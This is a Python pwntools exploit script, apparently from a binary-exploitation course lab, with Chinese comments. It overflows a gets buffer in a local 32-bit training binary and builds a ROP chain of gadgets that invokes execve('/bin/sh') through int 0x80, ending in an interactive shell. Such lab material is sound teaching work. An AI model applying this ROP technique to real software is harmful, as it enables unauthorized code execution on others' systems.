#!/usr/bin/env python3
"""实验 03 ret2syscall 利用脚本。

目标: experiments/03_ret2syscall/ret2syscall
      ELF32 i386, 静态链接, No PIE, No canary, NX enabled (GNU_STACK = RW)。

课件第 31-38 页思路: 二进制里没有 system 函数, 但有 '/bin/sh' 字符串;
NX 使栈不可执行, 不能放 shellcode, 于是用 ROP 拼出 execve 系统调用:
  eax = 0xb (execve 的系统调用号)
  ebx = addr('/bin/sh')
  ecx = 0   (argv = NULL)
  edx = 0   (envp = NULL)
  int 0x80

gadgets (ROPgadget + objdump 确认):
  pop eax ; ret              = 0x080bb196  (位于 _Unwind_GetDataRelBase+6)
  pop edx ; pop ecx ; pop ebx ; ret = 0x0806eb90 (位于 __lll_unlock_wake_private+0x20)
  int 0x80                   = 0x08049421  (位于 __libc_setup_tls+0x141)

'/bin/sh' 在 .rodata: 0x080BE408 (main 里 puts 的 0x080BE410 字符串紧邻其后)。

覆盖偏移: main 的 gets 读入 [esp+0x1c] 处的 buf, gdb 实测 buf 到返回地址
为 0x70 = 112 字节。

运行环境: WSL2 Ubuntu 24.04, glibc 2.39 (静态链接进样本), pwntools 4.15.1。
运行方式: python3 exp3.py
非交互验证: python3 verify.py
"""

from pwn import *

context.arch = 'i386'
context.log_level = 'info'

BINARY = './ret2syscall'

OFFSET = 0x70  # 112, buf -> main 返回地址

POP_EAX_RET = 0x080bb196
POP_EDX_ECX_EBX_RET = 0x0806eb90
INT_0x80 = 0x08049421
BINSH = 0x080be408  # "/bin/sh"

# execve("/bin/sh", NULL, NULL): eax=0xb, ebx=path, ecx=argv, edx=envp
CHAIN = [
    POP_EAX_RET, 0xb,
    POP_EDX_ECX_EBX_RET, 0, 0, BINSH,
    INT_0x80,
]


def exploit(p):
    """对已启动的进程 p 完成 ret2syscall, 返回 payload。"""
    p.recvuntil(b'What do you plan to do?')

    payload = b'A' * OFFSET
    for x in CHAIN:
        payload += p32(x)
    log.info(f'payload = {len(payload)} bytes')
    p.sendline(payload)
    return payload


def main():
    p = process(BINARY)
    exploit(p)
    # main 的 leave; ret 进入 ROP 链, int 0x80 后得到 /bin/sh。
    p.interactive()


if __name__ == '__main__':
    main()
